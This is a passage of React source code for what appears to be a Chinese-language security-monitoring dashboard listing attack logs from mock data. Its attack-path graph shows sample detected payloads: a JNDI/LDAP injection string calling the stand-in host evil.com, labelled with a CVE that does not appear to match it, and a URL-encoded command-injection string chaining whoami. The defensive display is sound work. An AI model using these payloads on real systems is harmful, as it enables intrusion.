                        onToggle: () => toggleNode(nodeId),
                    },
                });

                edges.push({
                    id: `e-clues-${index}`,
                    source: 'clues-parent',
                    target: nodeId,
                    animated: true,
                });

                // 扩展逻辑：命令注入 -> IP -> 漏洞 & Payload
                if (hasChildren && expandedNodes.has(nodeId)) {
                    // IP 节点
                    const ipNodeId = `${nodeId}-ip`;
                    nodes.push({
                        id: ipNodeId,
                        type: 'expandable',
                        position: { x: 900, y: cluesChildrenYs[index] },
                        data: {
                            label: '192.168.1.100（2）',
                            level: 3,
                            isExpanded: expandedNodes.has(ipNodeId),
                            children: [{ id: 'vuln-payload' }, { id: 'sibling-node' }], // 两个子节点
                            onToggle: () => toggleNode(ipNodeId),
                        },
                    });

                    edges.push({
                        id: `e-${nodeId}-ip`,
                        source: nodeId,
                        target: ipNodeId,
                        animated: true,
                    });

                    // 展开IP节点显示两个同级子节点
                    if (expandedNodes.has(ipNodeId)) {
                        // 1. 漏洞 & Payload 节点 (上移一点以避免重叠)
                        const infoNodeId = `${ipNodeId}-info`;
                        const payloadText = "cmd=${jndi:ldap://evil.com/exploit}";
                        const highlight = "${jndi:ldap://evil.com/exploit}";
                        const parts = payloadText.split(highlight);

                        const mergedLabel = (
                            <div style={{ textAlign: 'left', minWidth: '200px' }}>
                                <div style={{ fontWeight: 'bold', marginBottom: '8px', borderBottom: '1px solid #eee', paddingBottom: '4px' }}>
                                    命令注入: 漏洞利用CVE-2021-22005
                                </div>
                                <div style={{ fontFamily: 'monospace', fontSize: '12px', wordBreak: 'break-all' }}>
                                    <div style={{ color: '#666', marginBottom: '2px' }}>Payload:</div>
                                    {parts[0]}
                                    <span style={{ backgroundColor: '#fff566', color: '#000', padding: '0 2px' }}>{highlight}</span>
                                    {parts[1]}
                                </div>
                            </div>
                        );

                        nodes.push({
                            id: infoNodeId,
                            type: 'expandable',
                            position: { x: 1200, y: cluesChildrenYs[index] - 90 }, // Y轴向上偏移调整，使连线居中
                            data: {
                                label: mergedLabel,
                                level: 3,
                                isExpanded: false,
                                children: [],
                            },
                        });

                        edges.push({
                            id: `e-${ipNodeId}-info`,
                            source: ipNodeId,
                            target: infoNodeId,
                            type: 'smoothstep', // 使用 smoothstep 确保横平竖直
                            animated: true,
                        });

                        // 2. 新增的同级节点 (下移一点) - 异常行为
                        const siblingNodeId = `${ipNodeId}-sibling`;

                        const fileUploadLabel = (
                            <div style={{ textAlign: 'left', minWidth: '200px' }}>
                                <div style={{ fontWeight: 'bold', marginBottom: '8px', borderBottom: '1px solid #eee', paddingBottom: '4px' }}>
                                    命令注入: 请求中包含高危OS命令下载与网络请求特征,如:wget,ping,curl
                                </div>
                                <div style={{ fontFamily: 'monospace', fontSize: '12px', wordBreak: 'break-all' }}>
                                    <div style={{ color: '#666', marginBottom: '2px' }}>Payload:</div>
                                    command=test%20%26%26%20
                                    <span style={{ backgroundColor: '#fff556', color: '#000', padding: '0 2px' }}>whoami%26%26%20echo%20%22vulnerable%22</span>
                                </div>
                            </div>
                        );

                        nodes.push({
                            id: siblingNodeId,
                            type: 'expandable',
                            position: { x: 1200, y: cluesChildrenYs[index] + 30 }, // Y轴向下偏移调整，使连线居中
                            data: {
                                label: fileUploadLabel,
                                level: 3,
                                isExpanded: false,
                                children: [],
                            },
                        });
                        edges.push({
                            id: `e-${ipNodeId}-sibling`,
                            source: ipNodeId,
                            target: siblingNodeId,
                            type: 'smoothstep', // 使用 smoothstep 确保横平竖直
                            animated: true,
                        });
                    }
                }
            });
        }

        // 攻击事件节点（父节点居中于子节点）
        nodes.push({
            id: 'events-parent',
            type: 'expandable',
            position: { x: 300, y: eventsParentY },
            data: {
                label: `攻击事件 (${eventsData.length})`,
                level: 1,
                isExpanded: expandedNodes.has('events-parent'),
                children: eventsData,
                onToggle: () => toggleNode('events-parent'),
            },
        });

        edges.push({
            id: 'e-attack-events',
            source: 'attack-ip',
            target: 'events-parent',
            animated: true,
        });

        // 如果攻击事件展开，显示子节点
        if (expandedNodes.has('events-parent')) {
            eventsData.forEach((event, index) => {
                const isWebShell = event.name === 'WebShell攻击';
                nodes.push({
                    id: `event-${index}`,
                    type: 'expandable',
                    position: { x: 600, y: eventsChildrenYs[index] },
                    data: {
                        label: `${event.name} (${event.count})`,
                        level: 2,
                        bgColor: isWebShell ? '#f0f0f0' : '#fff',
                        isExpanded: false,
                        children: [],
                    },
                });

                edges.push({
                    id: `e-events-${index}`,
                    source: 'events-parent',
                    target: `event-${index}`,
                    animated: true,
                });
            });
        }

        return { nodes, edges };
    }, [expandedNodes, toggleNode, selectedLog]);

    const locationOptions = [
        {
            value: 'world',
            label: '世界',
            children: [
                { value: 'usa', label: '美国' },
                { value: 'uk', label: '英国' },
                { value: 'france', label: '法国' },
                { value: 'germany', label: '德国' },
                { value: 'italy', label: '意大利' },
                { value: 'spain', label: '西班牙' },
                { value: 'portugal', label: '葡萄牙' },
                { value: 'greece', label: '希腊' },
                { value: 'turkey', label: '土耳其' },
                { value: 'australia', label: '澳大利亚' },
                { value: 'canada', label: '加拿大' },
                { value: 'brazil', label: '巴西' },
                { value: 'argentina', label: '阿根廷' },
                { value: 'chile', label: '智利' },
                { value: 'peru', label: '秘鲁' },
                // ... 其他国家
            ]
        },
        {
            value: 'china',
            label: '中国',
            children: [
                { value: 'beijing', label: '北京' },
                { value: 'shanghai', label: '上海' },
                { value: 'guangzhou', label: '广州' },
                // ... 其他城市
            ]
        },
        {
            value: 'foreign',
            label: '国外',
            children: [
                { value: 'usa', label: '美国' },
                { value: 'uk', label: '英国' },
                { value: 'france', label: '法国' },
                { value: 'germany', label: '德国' },
                { value: 'italy', label: '意大利' },
                { value: 'spain', label: '西班牙' },
                { value: 'portugal', label: '葡萄牙' },
                { value: 'greece', label: '希腊' },
                { value: 'turkey', label: '土耳其' },
                { value: 'australia', label: '澳大利亚' },
                { value: 'canada', label: '加拿大' },
                { value: 'brazil', label: '巴西' },
                { value: 'argentina', label: '阿根廷' },
                { value: 'chile', label: '智利' },
                { value: 'peru', label: '秘鲁' },
                // ... 其他国家
            ]
        }
    ];

    // 工具函数
    const toggleModal = (key: keyof typeof modalState) => {
        setModalState(prev => ({ ...prev, [key]: !prev[key] }));
    };

    const addToFavorites = (ip: string, type: 'attack' | 'target') => {
        if (favoriteIps.includes(ip)) {
            // 如果已收藏，则取消收藏
            setFavoriteIps(prev => prev.filter(item => item !== ip));
            message.info('已取消收藏');
        } else {
            // 如果未收藏，则添加收藏
            setFavoriteIps(prev => [...prev, ip]);
            message.success('IP已添加到收藏夹');
        }

        // 更新localStorage
        const savedIps = JSON.parse(localStorage.getItem('favoriteIps') || '[]');
        const newSavedIps = favoriteIps.includes(ip)
            ? savedIps.filter((item: any) => item.ip !== ip)
            : [...savedIps, { ip, type, key: ip }];
        localStorage.setItem('favoriteIps', JSON.stringify(newSavedIps));
    };

    const filterData = useMemo(() => {
        return (data: any[]) => {
            return data.filter(item => {
                // 攻击次数范围筛选
                if (filterValues.attackCountMin !== undefined && item.attackCount < filterValues.attackCountMin) {
                    return false;
                }
                if (filterValues.attackCountMax !== undefined && item.attackCount > filterValues.attackCountMax) {
                    return false;
                }

                const matchesFilter = (key: keyof FilterValues) => {
                    if (key === 'attackCountMin' || key === 'attackCountMax') return true; // 已单独处理
                    if (!filterValues[key]) return true;
                    if (Array.isArray(filterValues[key])) {
                        return (filterValues[key] as string[]).includes(item[key]);
                    }
                    return item[key]?.toLowerCase().includes((filterValues[key] as string).toLowerCase());
                };

                return Object.keys(filterValues).every(key =>
                    key === 'location'
                        ? !filterValues.location?.length || matchesLocation(item.location, filterValues.location)
                        : matchesFilter(key as keyof FilterValues)
                );
            });
        };
    }, [filterValues]);

    const matchesLocation = (location: string, filterLocation: string[]) => {
        const [category, specific] = filterLocation;
        if (category === 'world') {
            return true;
        } else if (category === 'china') {
            return location === specific;
        } else if (category === 'foreign') {
            return location === specific;
        }
        return false;
    };

    const getTableColumns = (
        addToFavorites: (ip: string, type: 'attack' | 'target') => void,
        setSelectedLog: (log: any) => void,
        setIsDetailVisible: (visible: boolean) => void
    ) => {
        const renderIpColumn = (ip: string, type: 'attack' | 'target') => (
            <div style={{ display: 'flex', alignItems: 'center', width: '100%' }}>
                <Button
                    type="link"
                    style={{ padding: 0, minWidth: 32, marginRight: 8 }}
                    icon={favoriteIps.includes(ip) ? <StarFilled style={{ color: '#faad14' }} /> : <StarOutlined />}
                    onClick={(e) => {
                        e.stopPropagation();
                        addToFavorites(ip, type);
                    }}
                />
                <Typography.Link
                    copyable
                    style={{ width: type === 'attack' ? 160 : 180 }}
                    ellipsis
                    onClick={() => {
                        const route = type === 'attack' ? '/attack-ip-analysis' : '/attacked-ip-analysis';
                        window.location.href = `${route}?ip=${ip}`;
                    }}
                >
                    {ip}
                </Typography.Link>
            </div>
        );

        return [
            {
                title: '最近攻击时间',
                dataIndex: 'lastAttackTime',
                width: 180,
                sorter: (a: AttackLog, b: AttackLog) => dayjs(a.lastAttackTime).unix() - dayjs(b.lastAttackTime).unix(),
            },
            {
                title: '威胁等级',
                dataIndex: 'threatLevel',
                width: 100,
                sorter: (a: AttackLog, b: AttackLog) => {
                    const levelOrder = { '高危': 3, '中危': 2, '低危': 1 };
                    return (levelOrder[a.threatLevel as keyof typeof levelOrder] || 0) - (levelOrder[b.threatLevel as keyof typeof levelOrder] || 0);
                },
                render: (text: string) => {
                    const colors = {
                        '高危': 'red',
                        '中危': 'orange',
                        '低危': 'green',
                    };
                    return <Tag color={colors[text as keyof typeof colors]} bordered={false}>{text}</Tag>;
                },
            },
            {
                title: '威胁类型',
                dataIndex: 'intelType',
                width: 200,
            },
            {
                title: '攻击IP',
                dataIndex: 'attackIp',
                width: 220,
                render: (ip: string) => renderIpColumn(ip, 'attack'),
            },
            {
                title: '归属地',
                dataIndex: 'location',
                width: 160,
                render: (text: string) => {
                    const country = text.split('|')[0].trim();
                    const FlagComponent = getFlagComponent(country);
                    return (
                        <Space>
                            {FlagComponent && <FlagComponent style={{ width: 16 }} />}
                            {text}
                        </Space>
                    );
                }
            },
            {
                title: '被攻击IP',
                dataIndex: 'targetIp',
                width: 280,
                render: (text: string) => (
                    <div style={{ display: 'flex', alignItems: 'center', width: '100%' }}>
                        <Button
                            type="link"
                            style={{ padding: 0, minWidth: 32, marginRight: 8 }}
                            icon={favoriteIps.includes(text) ? <StarFilled style={{ color: '#faad14' }} /> : <StarOutlined />}
                            onClick={(e) => {
                                e.stopPropagation();
                                addToFavorites(text, 'target');
                            }}
                        />
                        <Space>
                            <Typography.Link
                                copyable
                                onClick={() => {
                                    window.location.href = `/attacked-ip-analysis?ip=${text}`;
                                }}
                            >
                                {text}
                            </Typography.Link>
                            <Tag color="blue" bordered={false}>内部资产</Tag>
                        </Space>
                    </div>
                )
            },
            {
                title: '攻击次数',
                dataIndex: 'attackCount',
                width: 100,
                sorter: (a: AttackLog, b: AttackLog) => a.attackCount - b.attackCount,
            },
            {
                title: '处理动作',
                dataIndex: 'action',
                width: 100,
                render: (text: string) => (
                    <Tag color={text === '阻断' ? 'red' : 'blue'} bordered={false}>{text}</Tag>
                )
            },
            {
                title: '告警分级',
                dataIndex: 'alertLevel',
                width: 100,
                render: (text: string) => (
                    <Tag color="geekblue" bordered={false}>{text}</Tag>
                )
            },
            {
                title: '命中情报源',
                dataIndex: 'intelSource',
                width: 140,
            },
            {
                title: '操作',
                key: 'operation',
                fixed: 'right' as const,
                width: 80,
                render: (_: any, record: any) => (
                    <Button
                        type="link"
                        onClick={() => {
                            setSelectedLog(record);
                            setIsDetailVisible(true);
                        }}
                        style={{ padding: '4px 8px' }}
                    >
                        详情
                    </Button>
                ),
            }
        ];
    };

    // 事件处理函数
    const handleFilter = (values: FilterValues) => setFilterValues(values);
    const handleReset = () => {
        form.resetFields();
        setFilterValues({});
    };

    const saveToLocalStorage = (filters: SavedFilter[]) => {
        localStorage.setItem('attackLogsSavedFilters', JSON.stringify(filters));
        setSavedFilters(filters);
    };

    const handleSaveFilter = () => {
        const currentValues = form.getFieldsValue();
        if (Object.keys(currentValues).every(key => !currentValues[key])) {
            message.warning('请至少设置一个搜索条件');
            return;
        }

        const newFilter: SavedFilter = {
            id: Date.now().toString(),
            name: filterName,
            conditions: currentValues,
            createTime: new Date().toLocaleString()
        };

        saveToLocalStorage([...savedFilters, newFilter]);
        toggleModal('isFilterModalVisible');
        setFilterName('');
        message.success('搜索条件保存成功');
    };

    // 副作用
    useEffect(() => {
        const saved = localStorage.getItem('attackLogsSavedFilters');
        if (saved) {
            setSavedFilters(JSON.parse(saved));
        }
    }, []);

    useEffect(() => {
        const savedIps = JSON.parse(localStorage.getItem('favoriteIps') || '[]');
        setFavoriteIps(savedIps.map((item: any) => item.ip));
    }, []);

    // 在组件加载时生成一次数据并保存
    useEffect(() => {
        const data = generateMockData();
        const levelOrder = { '高危': 3, '中危': 2, '低危': 1 };
        data.sort((a, b) => (levelOrder[b.threatLevel as keyof typeof levelOrder] || 0) - (levelOrder[a.threatLevel as keyof typeof levelOrder] || 0));
        setMockData(data);
    }, []);

    // 获取数据
    const columns = getTableColumns(addToFavorites, setSelectedLog, () => toggleModal('isDetailVisible'));
    // 使用保存的mock数据而不是每次重新生成
    // const data = generateMockData(); // 删除这行
    // 筛选操作后的模拟数据
    const filteredData = filterData(mockData); // 使用保存的mockData

    // 添加时间单位常量
    const timeUnits: TimeUnit[] = [
        { label: '分钟', value: 'minute', multiplier: 60 },
        { label: '小时', value: 'hour', multiplier: 3600 },
        { label: '天', value: 'day', multiplier: 86400 },
        { label: '月', value: 'month', multiplier: 2592000 },
        { label: '永久', value: 'forever', multiplier: -1 }
    ];

    // 优化时间单位切换的处理函数
    const handleTimeUnitChange = useCallback((value: string | number) => {
        const newTimeUnit = value.toString();

        if (newTimeUnit === 'forever') {
            prevDurationRef.current = duration;
        } else if (timeUnit === 'forever') {
            prevDurationRef.current = duration;
        }

        setTimeUnit(newTimeUnit);
    }, [timeUnit, duration]);

    const handleConfirmAddToList = () => {
        const selectedUnit = timeUnits.find(unit => unit.value === timeUnit);
        let totalSeconds = 0;

        if (selectedUnit?.value === 'forever') {
            totalSeconds = -1;
        } else if (selectedUnit) {
            totalSeconds = duration * selectedUnit.multiplier;
        }

        message.success(`已将IP ${selectedLog?.attackIp} 添加到${listType === 'black' ? '黑' : '白'}名单，时长：${totalSeconds === -1 ? '永久' : `${duration}${selectedUnit?.label}`}`);
        setTimeModalVisible(false);
    };

    // 攻击次数范围输入组件
    const AttackCountRangeInput: React.FC<{
        value?: { min: number | null; max: number | null };
        onChange?: (val: { min: number | null; max: number | null }) => void;
    }> = ({ value, onChange }) => {
        const [inputRef, setInputRef] = useState<HTMLDivElement | null>(null);
        const [popupPosition, setPopupPosition] = useState<'left' | 'right'>('left');
        const [isVisible, setIsVisible] = useState(false);
        const [localRange, setLocalRange] = useState<{ min: number; max: number }>({
            min: 0,
            max: 0
        });

        useEffect(() => {
            if (isVisible) {
                setLocalRange({
                    min: value?.min || 0,
                    max: value?.max || 0
                });
                calculatePosition();
                document.addEventListener('mousedown', handleClickOutside);
                return () => {
                    document.removeEventListener('mousedown', handleClickOutside);
                };
            }
        }, [isVisible, inputRef]);

        const handleClickOutside = (e: MouseEvent) => {
            if (inputRef && !inputRef.contains(e.target as Node)) {
                setIsVisible(false);
            }
        };

        const calculatePosition = () => {
            if (inputRef) {
                const rect = inputRef.getBoundingClientRect();
                const windowWidth = window.innerWidth;
                const popupWidth = 300;
                if (rect.left + popupWidth > windowWidth - 20) {
                    setPopupPosition('right');
                } else {
                    setPopupPosition('left');
                }
            }
        };

        const handleConfirm = () => {
            onChange?.({
                min: localRange.min || null,
                max: localRange.max || null
            });
            // 同步到form
            form.setFieldsValue({
                attackCountMin: localRange.min || undefined,
                attackCountMax: localRange.max || undefined
            });
            setIsVisible(false);
        };

        const handleReset = () => {
            setLocalRange({ min: 0, max: 0 });
            onChange?.({ min: null, max: null });
            form.setFieldsValue({
                attackCountMin: undefined,
                attackCountMax: undefined
            });
        };

        const getDisplayText = () => {
            if (!value?.min && !value?.max) return '';
            const parts = [];
            if (value?.min) parts.push(`≥${value.min}`);
            if (value?.max) parts.push(`≤${value.max}`);
            return parts.join(' 且 ');
        };

        return (
            <div style={{ position: 'relative' }} ref={setInputRef}>
                <Input
                    placeholder="点击设置范围"
                    value={getDisplayText()}
                    readOnly
                    style={{ width: '100%' }}
                    prefix={
                        <span style={{ color: 'rgba(0, 0, 0, 0.45)', marginRight: 9 }}>
                            攻击次数
                        </span>
                    }
                    allowClear
                    onClear={() => {
                        onChange?.({ min: null, max: null });
                        form.setFieldsValue({
                            attackCountMin: undefined,
                            attackCountMax: undefined
                        });
                    }}
                    onClick={() => setIsVisible(!isVisible)}
                />
                {isVisible && (
                    <div
                        style={{
                            position: 'absolute',
                            top: '100%',
                            [popupPosition === 'left' ? 'left' : 'right']: 0,
                            zIndex: 1000,
                            backgroundColor: 'white',
                            border: '1px solid #d9d9d9',
                            borderRadius: '6px',
                            boxShadow: '0 6px 16px 0 rgba(0, 0, 0, 0.08), 0 3px 6px -4px rgba(0, 0, 0, 0.12), 0 9px 28px 8px rgba(0, 0, 0, 0.05)',
                            padding: '12px',
                            minWidth: '300px',
                            marginTop: '4px'
                        }}
                        onMouseDown={(e) => e.stopPropagation()}
                        onClick={(e) => e.stopPropagation()}
                    >
                        <div style={{ marginBottom: '16px' }}>
                            <div style={{ marginBottom: '12px', fontSize: '14px', fontWeight: 500 }}>设置攻击次数范围</div>
                            <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'center' }}>
                                <InputNumber
                                    min={0}
                                    value={localRange.min}
                                    onChange={(val) => setLocalRange(prev => ({ ...prev, min: val || 0 }))}
                                    style={{ width: '120px' }}
                                    placeholder="最小值"
                                    onMouseDown={(e) => e.stopPropagation()}
                                    onClick={(e) => e.stopPropagation()}
                                />
                                <span style={{ margin: '0 8px', color: '#999' }}>-</span>
                                <InputNumber
                                    min={0}
                                    value={localRange.max}
                                    onChange={(val) => setLocalRange(prev => ({ ...prev, max: val || 0 }))}
                                    style={{ width: '120px' }}
                                    placeholder="最大值"
                                    onMouseDown={(e) => e.stopPropagation()}
                                    onClick={(e) => e.stopPropagation()}
                                />
                            </div>
                        </div>
                        <div style={{ borderTop: '1px solid #f0f0f0', paddingTop: '8px', display: 'flex', justifyContent: 'flex-end' }}>
                            <Space>
                                <Button
                                    size="small"
                                    onClick={(e) => {
                                        e.stopPropagation();
                                        handleReset();
                                    }}
                                    onMouseDown={(e) => e.stopPropagation()}
                                >
                                    重置
                                </Button>
                                <Button
                                    size="small"
                                    type="primary"
                                    onClick={(e) => {
                                        e.stopPropagation();
                                        handleConfirm();
                                    }}
                                    onMouseDown={(e) => e.stopPropagation()}
                                >
                                    确定
                                </Button>
                            </Space>
                        </div>
                    </div>
                )}
            </div>
        );
    };

    // 攻击次数范围状态
    const [attackCountRange, setAttackCountRange] = useState<{ min: number | null; max: number | null }>({ min: null, max: null });

    // 渲染函数
    const renderFilterForm = () => (
        <Form form={form} onFinish={handleFilter} style={{ marginBottom: 24 }}>
            <Row gutter={[16, 16]}>
                <Col span={4}>
                    <Form.Item name="quickSearch" style={{ marginBottom: 0 }}>
                        <LabelSelect
                            label="快捷搜索"
                            placeholder="请选择"
                        >
                        </LabelSelect>
                    </Form.Item>
                </Col>
                <Col span={4}>
                    <Form.Item name="threatLevel" style={{ marginBottom: 0 }}>
                        <LabelSelect
                            label="威胁等级"
                            allowClear
                            placeholder="请选择威胁等级"
                            options={FILTER_OPTIONS.threatLevel.map(item => ({ label: item, value: item }))}
                        />
                    </Form.Item>
                </Col>
                <Col span={4}>
                    <Form.Item name="intelType" style={{ marginBottom: 0 }}>
                        <LabelSelect
                            label="威胁类型"
                            allowClear
                            placeholder="请选择威胁类型"
                            options={FILTER_OPTIONS.intelType.map(item => ({ label: item, value: item }))}
                        />
                    </Form.Item>
                </Col>
                <Col span={4}>
                    <Form.Item name="attackIp" style={{ marginBottom: 0 }}>
                        <LabelInput
                            label="攻击IP"
                            placeholder="请输入攻击IP"
                            allowClear
                        />
                    </Form.Item>
                </Col>
                <Col span={4}>
                    <Form.Item name="location" style={{ marginBottom: 0 }}>
                        <LabelCascader
                            label="归属地"
                            options={locationOptions}
                            placeholder="请选择"
                        />
                    </Form.Item>
                </Col>
                <Col span={4}>
                    <Form.Item name="targetIp" style={{ marginBottom: 0 }}>
                        <LabelInput
                            label="被攻击IP"
                            placeholder="请输入被攻击IP"
                            allowClear
                        />
                    </Form.Item>
                </Col>
                <Col span={4}>
                    <Form.Item style={{ marginBottom: 0 }}>
                        <AttackCountRangeInput
                            value={attackCountRange}
                            onChange={(val) => {
                                setAttackCountRange(val);
                                setFilterValues(prev => ({
                                    ...prev,
                                    attackCountMin: val.min ?? undefined,
                                    attackCountMax: val.max ?? undefined
                                }));
                            }}
                        />
                    </Form.Item>
                </Col>
                <Col span={4}>
                    <Form.Item name="action" style={{ marginBottom: 0 }}>
                        <LabelSelect
                            label="处理动作"
                            allowClear
                            placeholder="请选择处理动作"
                            options={FILTER_OPTIONS.action.map(item => ({ label: item, value: item }))}
                        />
                    </Form.Item>
                </Col>
                <Col span={4}>
                    <Form.Item name="intelSource" style={{ marginBottom: 0 }}>
                        <LabelSelect
                            label="命中情报源"
                            allowClear
                            placeholder="请选择情报源"
                            options={FILTER_OPTIONS.intelSource.map(item => ({ label: item, value: item }))}
                        />
                    </Form.Item>
                </Col>
                <Col span={8} style={{ display: 'flex', alignItems: 'flex-end' }}>
                    <Form.Item style={{ marginBottom: 0 }}>
                        <Space>
                            <Button type="primary" htmlType="submit" icon={<SearchOutlined />}>
                                搜索
                            </Button>
                            <Button onClick={handleReset} icon={<ReloadOutlined />}>
                                重置
                            </Button>
                            <Button onClick={() => toggleModal('isFilterModalVisible')} icon={<SaveOutlined />}>
                                保存条件
                            </Button>
                            <Button
                                icon={<StarOutlined />}
                                onClick={() => toggleModal('isIpDrawerVisible')}
                            >
                                IP收藏
                            </Button>
                        </Space>
                    </Form.Item>
                </Col>
            </Row>
        </Form>
    );

    // 返回JSX
    return (
        <div>
            <AttackTrendCard
                trendData={[
                    { date: '2025年1月7日', high: 934, medium: 1498, low: 3065 },
                    { date: '2025年1月8日', high: 856, medium: 1389, low: 2987 },
                    { date: '2025年1月9日', high: 912, medium: 1456, low: 3123 },
                    { date: '2025年1月10日', high: 934, medium: 1498, low: 3065 },
                    { date: '2025年1月11日', high: 856, medium: 1389, low: 2987 },
                    { date: '2025年1月12日', high: 912, medium: 1456, low: 3123 },
                    { date: '2025年1月13日', high: 934, medium: 1498, low: 3065 },
                ]}
                intelTypeData={[
                    { type: '注入攻击', count: 3567, percentage: 35.67 },
                    { type: 'XSS攻击', count: 2845, percentage: 28.45 },
                    { type: '暴力破解', count: 1789, percentage: 17.89 },
                    { type: '僵尸网络', count: 1234, percentage: 12.34 },
                    { type: '漏洞利用', count: 565, percentage: 5.65 },
                    { type: '其他攻击', count: 432, percentage: 4.32 },
                    { type: 'SQL注入', count: 298, percentage: 2.98 },
                    { type: '命令注入', count: 256, percentage: 2.56 },
                    { type: '文件包含', count: 189, percentage: 1.89 },
                    { type: '目录遍历', count: 145, percentage: 1.45 }
                ]}
            />

            {/* 筛选和表格区域 */}
            <Card
                style={{
                    backgroundColor: 'white',
                    position: 'relative',
                    zIndex: 1
                }}
            >
                {renderFilterForm()}
                {/* 条件渲染按钮 */}
                {selectedRows.length > 0 && (
                    <div style={{ marginBottom: 16 }}>
                        <Space>
                            <Button icon={<ExportOutlined />}>
                                导出{selectedRows.length > 0 ? `(${selectedRows.length})` : ''}
                            </Button>
                            <Button icon={<DeleteOutlined />} onClick={() => setSelectedRows([])}>
                                清空{selectedRows.length > 0 ? `(${selectedRows.length})` : ''}
                            </Button>
                        </Space>
                    </div>
                )}

                <div style={{ position: 'relative' }}>
                    <Table
                        columns={columns}
                        dataSource={filteredData}
                        rowSelection={{
                            selectedRowKeys: selectedRows.map(row => row.key),
                            onChange: (_, rows) => setSelectedRows(rows),
                            columnWidth: 50
                        }}
                        scroll={{
                            x: 1720,
                            scrollToFirstRowOnChange: true
                        }}
                        pagination={{
                            total: filteredData.length,
                            pageSize: 10,
                            showSizeChanger: true,
                            showQuickJumper: true,
                            showTotal: (total) => `共 ${total} 条记录`,
                        }}
                        className="attack-logs-table"
                    />
                </div>
            </Card>

            {/* 添加 IP收藏夹抽屉组件 */}
            <Drawer
                title="IP收藏"
                placement="right"
                width={600}
                onClose={() => toggleModal('isIpDrawerVisible')}
                open={modalState.isIpDrawerVisible}
            >
                <Row gutter={[16, 16]} style={{ marginBottom: 16 }}>
                    <Col flex="auto">
                        <Input placeholder="请输入IP地址" />
                    </Col>
                    <Col>
                        <Button type="primary">搜索</Button>
                    </Col>
                </Row>

                <Table
                    columns={[
                        {
                            title: 'IP',
                            dataIndex: 'ip',
                            key: 'ip',
                        },
                        {
                            title: '类型',
                            dataIndex: 'type',
                            key: 'type',
                            render: (text: string) => (
                                <Tag color="blue" bordered={false}>{text}</Tag>
                            )
                        },
                        {
                            title: '操作',
                            key: 'action',
                            render: () => (
                                <Button
                                    type="link"
                                    danger
                                >
                                    删除
                                </Button>
                            )
                        }
                    ]}
                    dataSource={[
                        {
                            key: '1',
                            ip: '192.168.1.100',
                            type: '攻击IP'
                        },
                        {
                            key: '2',
                            ip: '10.0.0.123',
                            type: '被攻击IP'
                        },
                        {
                            key: '3',
                            ip: '172.16.0.50',
                            type: '攻击IP'
                        },
                        {
                            key: '4',
                            ip: '192.168.0.234',
                            type: '被攻击IP'
                        }
                    ]}
                    pagination={false}
                />
            </Drawer>

            {/* 添加保存筛选条件的 Modal */}
            <Modal
                title="保存搜索条件"
                open={modalState.isFilterModalVisible}
                onOk={handleSaveFilter}
                onCancel={() => {
                    toggleModal('isFilterModalVisible');
                    setFilterName('');
                }}
                okText="保存"
                cancelText="取消"
            >
                <Form layout="vertical">
                    <Form.Item style={{ marginBottom: 0 }}>
                        <LabelInput
                            label="条件名称"
                            required
                            placeholder="请输入条件名称"
                            value={filterName}
                            onChange={(e: React.ChangeEvent<HTMLInputElement>) => setFilterName(e.target.value)}
                        />
                    </Form.Item>
                </Form>
            </Modal>

            <Drawer
                title={
                    <div style={{ display: 'flex', alignItems: 'center', justifyContent: 'space-between' }}>
                        <Typography.Title level={4} style={{ margin: 0, fontSize: '18px' }}>攻击日志详情</Typography.Title>
                    </div>
                }
                placement="right"
                width="clamp(1000px, 50%, 100%)"
                onClose={() => setSelectedLog(null)}
                open={!!selectedLog}
            >
                <Card title="告警信息详情" style={{ marginBottom: 16 }} styles={{ body: { padding: '24px 6px' } }}>
                    <AttackPathVisualization
                        attackerInfo={{
                            ip: selectedLog?.attackIp || '',
                            time: selectedLog?.lastAttackTime || '',
                            location: selectedLog?.location || '',
                        }}
                        deviceInfo={{
                            intelType: selectedLog?.intelType || '',
                            rule: selectedLog?.rule || '未知规则',
                            intelSource: selectedLog?.intelSource || '',
                        }}
                        victimInfo={{
                            ip: selectedLog?.targetIp || '',
                            port: selectedLog?.targetPort || '',
                            assetGroup: selectedLog?.assetGroup || '默认资产组',
                        }}
                        attackStatus={selectedLog?.attackStatus}
                        threatLevel={selectedLog?.threatLevel || ''}
                        action={selectedLog?.action || ''}
                        onAddToBlacklist={(ip) => {
                            setSelectedLog({ ...selectedLog, attackIp: ip });
                            setListType('black');
                            setTimeModalVisible(true);
                        }}
                        onAddToWhitelist={(ip) => {
                            setSelectedLog({ ...selectedLog, attackIp: ip });
                            setListType('white');
                            setTimeModalVisible(true);
                        }}
                    />
                    <div style={{ marginTop: 14, padding: '0 20px' }}>
                        <div style={{ marginBottom: 8 }}>
                            <span style={{ color: 'rgba(0, 0, 0, 0.45)', fontSize: '14px' }}>情报标签：</span>
                        </div>
                        <div style={{
                            backgroundColor: '#fafafa',
                            padding: '12px 16px',
                            borderRadius: '4px',
                            display: 'flex',
                            flexWrap: 'wrap',
                            gap: '8px'
                        }}>
                            {selectedLog?.tags?.map((tag: string, index: number) => (
                                <Tag
                                    key={index}
                                    color="geekblue"
                                    bordered={false}
                                    style={{ margin: 0 }}
                                >
                                    {tag}
                                </Tag>
                            ))}
                            {(!selectedLog?.tags || selectedLog.tags.length === 0) && (
                                <span style={{ color: 'rgba(0, 0, 0, 0.25)' }}>暂无情报标签</span>
                            )}
                        </div>

                        <div style={{
                            marginTop: 14,
                            padding: '12px 16px',
                            background: '#fafafa',
                            borderRadius: '4px'
                        }}>
                            <Typography.Paragraph style={{ marginBottom: '8px' }}>
                                <Typography.Text strong>{selectedLog?.attackIp}</Typography.Text> 根据情报显示，此IP处于<Typography.Text strong> 持续活跃期</Typography.Text> ，近期攻击过<Typography.Text strong> 中****院、北****司 </Typography.Text>等单位组织，常见的攻击手法包括但不限于<Typography.Text strong> SQL注入、钓鱼 </Typography.Text>等，偏好的攻击行业包括<Typography.Text strong> 航天、能源 </Typography.Text>等，历史上关联过<Typography.Text strong> 海莲花 </Typography.Text>组织。
                            </Typography.Paragraph>
                            <Typography.Paragraph style={{ marginBottom: '8px' }}>
                                此IP最近攻击我方资产共计<Typography.Text strong style={{ color: '#ff4d4f' }}> 1023 </Typography.Text>次，其攻击行为偏好<Typography.Text strong> 命令注入，反序列化漏洞 </Typography.Text>等。均已被<Typography.Text strong style={{ color: '#ff4d4f' }}> K01发现并证实 </Typography.Text>，且提供完整的证据链信息。针对<Typography.Text strong> {selectedLog?.attackIp} </Typography.Text>建议处置为加入黑名单，建议时间为<Typography.Text strong style={{ color: '#ff4d4f' }}> 1个月 </Typography.Text>。
                            </Typography.Paragraph>
                        </div>
                    </div>
                </Card>

                <Tabs
                    items={[
